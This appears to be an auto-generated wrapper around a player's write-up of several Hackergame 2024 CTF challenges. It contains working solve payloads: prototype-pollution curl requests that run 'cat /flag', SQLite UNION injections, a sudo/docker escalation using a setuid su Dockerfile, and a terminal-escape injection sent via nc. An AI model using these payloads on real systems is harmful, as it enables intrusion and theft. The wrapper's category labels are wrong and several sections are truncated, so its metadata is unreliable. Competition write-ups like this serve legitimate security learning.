# Hackergame 2024 游记

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B171B3EFE3FA3C10`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/Leohearts/readme.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Leohearts/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `hash_cracking`
**Platform:** Unknown
**Difficulty:** 

## Description

openscad <REDACTED_FLAG> 看到有人真的去下单 3D 打印了一个🌚

## Concept

openscad <REDACTED_FLAG> 看到有人真的去下单 3D 打印了一个🌚

## Objective

Reproduce the documented solution for Hackergame 2024 游记 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 比大小王
- PowerfulShell
- PowerfulShell (command 2)
- Node.js is Web Scale

## Tools

curl, netcat, python, file, binwalk, openssl, docker

## Phases

### analysis: 比大小王

<REDACTED_FLAG>

```javascript
for (i in state.values){
    console.log(state.values[i])
    if (state.values[i][0] > state.values[i][3]){
        state.inputs.push(">");
    }      
    else {
        state.inputs.push("<");
    }
}
submit(state.inputs)
```

### exploitation: PowerfulShell

即使贝壳早已破碎，也请你成为 PowerfulShell 之王。 题目逻辑： _是input ~是players 于是构建 就拿到shell了 <REDACTED_FLAG>

```bash
#!/bin/bash

FORBIDDEN_CHARS="'\";,.%^*?!@#%^&()> '
        if ! read input; then
            echo "EOF detected, exiting..."
            break
        fi
        if [[ $input =~ [$FORBIDDEN_CHARS] ]]; then
            echo "Not Powerful Enough :)"
            exit
        else
            eval $input
        fi
    done
}

PowerfulShell
```

### exploitation: PowerfulShell (command 2)

即使贝壳早已破碎，也请你成为 PowerfulShell 之王。 题目逻辑： _是input ~是players 于是构建 就拿到shell了 <REDACTED_FLAG>

```bash
__=~ # /players
___=`${__:2:1}${__:7:1}` # `ls` = PowerfulShell.sh
____=${___:14:2} # sh
```

### analysis: Node.js is Web Scale

源代码： {"key":"proto","value": {"a": 114514}} OK 呃呃呃，还有什么好说的，污染就完事了

```javascript
// server.js
const express = require("express");
const bodyParser = require("body-parser");
const path = require("path");
const { execSync } = require("child_process");

const app = express();
app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, "public")));

let cmds = {
  getsource: "cat server.js",
  test: "echo 'hello, world!'",
};

let store = {};

// GET /api/store - Retrieve the current KV store
app.get("/api/store", (req, res) => {
  res.json(store);
});

// POST /set - Set a key-value pair in the store
app.post("/set", (req, res) => {
  const { key, value } = req.body;

  const keys = key.split(".");
  let current = store;

  for (let i = 0; i  {
  const key = req.query.key;
  const keys = key.split(".");

  let current = store;
  for (let i = 0; i  {
  const key = req.query.cmd;
  const cmd = cmds[key];
  res.setHeader("content-type", "text/plain");
  res.send(execSync(cmd).toString());
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

// Start the server
const PORT = 3000;
app.listen(PORT, () => {
  console.log(`KV Service is running on port ${PORT}`);
});
```

**Expected:** leohearts@leohearts-ThinkBook ~> curl https://chal03-je7wvtda.hack-challenge.lug.ustc.edu.cn:8443/set -H 'Content-Type: application/json' -d '{"key":"__proto__.__proto__.__proto__.flag","value":"cat /flag"}'
{"message":"OK"}⏎                                                                                                       leohearts@leohearts-ThinkBook ~> curl https://chal03-je7wvtda.hack-challenge.lug.ustc.edu.cn:8443/execute'?cmd=flag'
<REDACTED_FLAG>

### analysis: PaoluGPT

一开始还以为是LLM题，结果... 由于 GPU 机房火灾，目前聊天功能暂不可用，预计下周恢复。 🌚 给了附件，关键函数： sqlite 的简单 sql 注入 /view?conversation_id=e63f1024-1097-4e34-b943-457c92dc881'(urlencode "'union select 1,group_concat(sql) FROM sqlite_schema limit '1") CREATE TABLE messages (id text primary key, title text, contents text, shown boolean) 就这一个表 'union select 1,group_concat(contents) FROM messages where shown = false limit '1 <REDACTED_FLAG> 但是这个只是 "窥视未知" 的 flag, 还有一个 "千里挑一" 所以直接全搜一下

```python
from flask import Flask, request, render_template, session, redirect, url_for, make_response
import hashlib
import OpenSSL
import base64
from dataclasses import dataclass
from database import execute_query
import secrets

app = Flask(__name__)
app.secret_key = secrets.token_urlsafe(64)

app.config["MAX_CONTENT_LENGTH"] = 2 * 1024 * 1024

with open("./cert.pem") as f:
    cert = OpenSSL.crypto.load_certificate(OpenSSL.crypto.FILETYPE_PEM, f.read())

@app.before_request
def check():
    if request.path.startswith("/static/"):
        return
    if request.args.get("token"):
        try:
            token = <REDACTED_SECRET>"token")
            id, sig = token.split(":", 1)
            sig = base64.b64decode(sig, validate=True)
            OpenSSL.crypto.verify(cert, sig, id.encode(), "sha256")
            session["token"] = token
        except Exception:
            session["token"] = None
        return redirect(url_for("index"))
    if session.get("token") is None:
        return make_response(render_template("error.html"), 403)

@dataclass
class Message:
    id: str
    title: str
    contents: str

def sha256(msg: bytes):
    return hashlib.sha256(msg).hexdigest()

def get_user_id():
    return session['token'].split(":", 1)[0]

@app.route("/")
def index():
    return render_template("index.html")

@app.route("/chat")
def chat():
    return render_template("chat.html")

@app.route("/list")
def list():
    results = execute_query("select id, title from messages where shown = true", fetch_all=True)
    messages = [Message(m[0], m[1], None) for m in results]
    return render_template("list.html", messages=messages)

@app.route("/view")
def view():
    conversation_id = request.args.get("conversation_id")
    results = execute_query(f"select title, contents from messages where id = '{conversation_id}'")
    return render_template("view.html", message=Message(None, results[0], results[1]))

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=13091)
```

### analysis: PaoluGPT (command 2)

一开始还以为是LLM题，结果... 由于 GPU 机房火灾，目前聊天功能暂不可用，预计下周恢复。 🌚 给了附件，关键函数： sqlite 的简单 sql 注入 /view?conversation_id=e63f1024-1097-4e34-b943-457c92dc881'(urlencode "'union select 1,group_concat(sql) FROM sqlite_schema limit '1") CREATE TABLE messages (id text primary key, title text, contents text, shown boolean) 就这一个表 'union select 1,group_concat(contents) FROM messages where shown = false limit '1 <REDACTED_FLAG> 但是这个只是 "窥视未知" 的 flag, 还有一个 "千里挑一" 所以直接全搜一下

```bash
curl -H 'Cookie: session=xxxxxx' 'https://chal01-7tb9vrf4.hack-challenge.lug.ustc.edu.cn:8443/view?conversation_id=e63f1024-1097-4e34-b943-457c92dc881'(urlencode "'union select 1,group_concat(contents) FROM messages where contents like '%flag%' limit '1") | grep flag
<REDACTED_FLAG>
<REDACTED_FLAG>
```

### analysis: 无法获得的秘密

小 A 有一台被重重限制的计算机，不仅没有联网，而且你只能通过 VNC 使用键鼠输入，看视频输出。上面有个秘密文件位于 /secret，你能帮他把文件丝毫不差地带出来吗？ 让选手从一个只有键盘鼠标输入，显示器输出的vnc偷一个512k的文件 太好玩辣！ 想起最近小音的一个用二维码传文件的项目 qrs 打包编译这个项目，然后写个脚本用 base64 把 .tar.zstd 传进去 firefox 会卡死，chrome 五分钟左右可以传好 然后对着手机拍照就好了 :3 [视频] <REDACTED_FLAG>

```javascript
// let content = await window.parent.document.body.querySelector("input").files[0].bytes()
let content = await window.parent.document.body.querySelector("input").files[0].stream().getReader().read()
window.UI = UI // 在connect打断点
for (i in content.value){
  // UI.sendKey(content[i])
    console.log(i)
    UI.sendKey(content.value[i])
}
```

### privilege_escalation: No Enough Privilege

没有网络但是可以 rz ，我们在本地 docker save alpine 传到远程的 /tmp brw-rw---- 1 root disk 253, 16 Nov 7 17:09 /dev/vdb 注意到了吗？ sudo 只是不让我们用 root 和 0 ,没说不让用 disk 呀。 所以可以 sudo docker run --rm -u 1000:1000 --user 1000:disk -it -v /dev/vdb:/flag --privileged alpine <REDACTED_FLAG> 感觉不像是预期解，估计是想要我们做一个自己的 suid 上去的。 来看第二小题：

```bash
dockerv:~$ sudo -l
User user may run the following commands on dockerv:
    (root) NOPASSWD: /usr/bin/docker run --rm -u 1000\:1000 *, /usr/bin/docker
        image load, !/usr/bin/docker * -u0*, !/usr/bin/docker * -u?0*,
        !/usr/bin/docker * --user?0*, !/usr/bin/docker * -ur*, !/usr/bin/docker
        * -u?r*, !/usr/bin/docker * --user?r*
```

### analysis: Unbreakable!

先看看 sudo -l 一样的幽默黑名单，写两次 security-opt 就可以 root 当然我们先构造一个带自己的 suid 和 passwd 的 dockerfile : docker build 好传上去，然后跑它： sudo docker run --rm --security-opt=no-new-privileges -u 1000:1000 -it --security-opt=no-new-privileges=false -v /dev:/devv hack su 后虽然还是不能直接操作 device ,但是我们可以 chmod 777 后回到主机，就可以 cat /dev/vdb 了。 <REDACTED_FLAG>

```bash
User user may run the following commands on dockerv:
    (root) NOPASSWD: /usr/bin/docker run --rm --security-opt\=no-new-privileges
        -u 1000\:1000 *, /usr/bin/docker image load, !/usr/bin/docker * -u0*,
        !/usr/bin/docker * -u?0*, !/usr/bin/docker * --user?0*,
        !/usr/bin/docker * -ur*, !/usr/bin/docker * -u?r*, !/usr/bin/docker *
        --user?r*, !/usr/bin/docker * --privileged*, !/usr/bin/docker *
        --device*
```

### analysis: Unbreakable! (command 2)

先看看 sudo -l 一样的幽默黑名单，写两次 security-opt 就可以 root 当然我们先构造一个带自己的 suid 和 passwd 的 dockerfile : docker build 好传上去，然后跑它： sudo docker run --rm --security-opt=no-new-privileges -u 1000:1000 -it --security-opt=no-new-privileges=false -v /dev:/devv hack su 后虽然还是不能直接操作 device ,但是我们可以 chmod 777 后回到主机，就可以 cat /dev/vdb 了。 <REDACTED_FLAG>

Documented artifact:
FROM busybox
COPY passwd /etc/passwd
RUN chmod +s /bin/su
CMD ["sh"]

### analysis: 动画分享

为了给同学分享动画片，小 T 启动了自己之前用超安全的 Rust 语言写的 Web server，允许你访问「当前目录」的文件，当然了，flag 可不在当前目录。不过因为快到饭点了，小 T 还没来得及复制视频文件到对应的目录，于是就只在自己最常使用的、几年前编译的某祖传终端模拟器里面跑起了自己的 fileserver，然后就去锁屏吃饭了。 小 T：「诶，我不过就分享个文件，而且目录里面也没别的东西，所以没关系吧～而且我特地搞了个 chroot，就算我真写出了什么漏洞，你也休想看到我的 flag！」 请提交一个程序，题目环境会在模拟小 T 的环境运行之后，降权运行你的程序： 如果你能让小 T 的 fileserver 无法正常响应请求（例如让 fileserver 退出），你可以获得第一小题的 flag。 第二小题的 flag 在 /flag2，你需要想办法得到这个文件的内容。 环境限制总 PID 数为 64。 本题的小题名称很有趣，第一题叫 "只要不停下 HTTP 服务，响应就会不断延伸", 第二题叫 "希望的终端模拟器，连接着我们的羁绊" 前者有点误导性，其实并不是让这个单线程的we

```bash
#!/bin/sh
printf '\r\eZ\eC\eP$q\rcat /flag*\r\eP$q\e\\' | nc 127.0.0.1 8000
```

### analysis: 动画分享 (command 2)

为了给同学分享动画片，小 T 启动了自己之前用超安全的 Rust 语言写的 Web server，允许你访问「当前目录」的文件，当然了，flag 可不在当前目录。不过因为快到饭点了，小 T 还没来得及复制视频文件到对应的目录，于是就只在自己最常使用的、几年前编译的某祖传终端模拟器里面跑起了自己的 fileserver，然后就去锁屏吃饭了。 小 T：「诶，我不过就分享个文件，而且目录里面也没别的东西，所以没关系吧～而且我特地搞了个 chroot，就算我真写出了什么漏洞，你也休想看到我的 flag！」 请提交一个程序，题目环境会在模拟小 T 的环境运行之后，降权运行你的程序： 如果你能让小 T 的 fileserver 无法正常响应请求（例如让 fileserver 退出），你可以获得第一小题的 flag。 第二小题的 flag 在 /flag2，你需要想办法得到这个文件的内容。 环境限制总 PID 数为 64。 本题的小题名称很有趣，第一题叫 "只要不停下 HTTP 服务，响应就会不断延伸", 第二题叫 "希望的终端模拟器，连接着我们的羁绊" 前者有点误导性，其实并不是让这个单线程的we

```bash
printf "GET \x80" | nc 127.0.0.1 8000 # 不知为何这样远程行不通，只能base64
echo R0VUIIA= | base64 -d | nc 127.0.0.1 8000
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/Leohearts/readme.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Leohearts/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
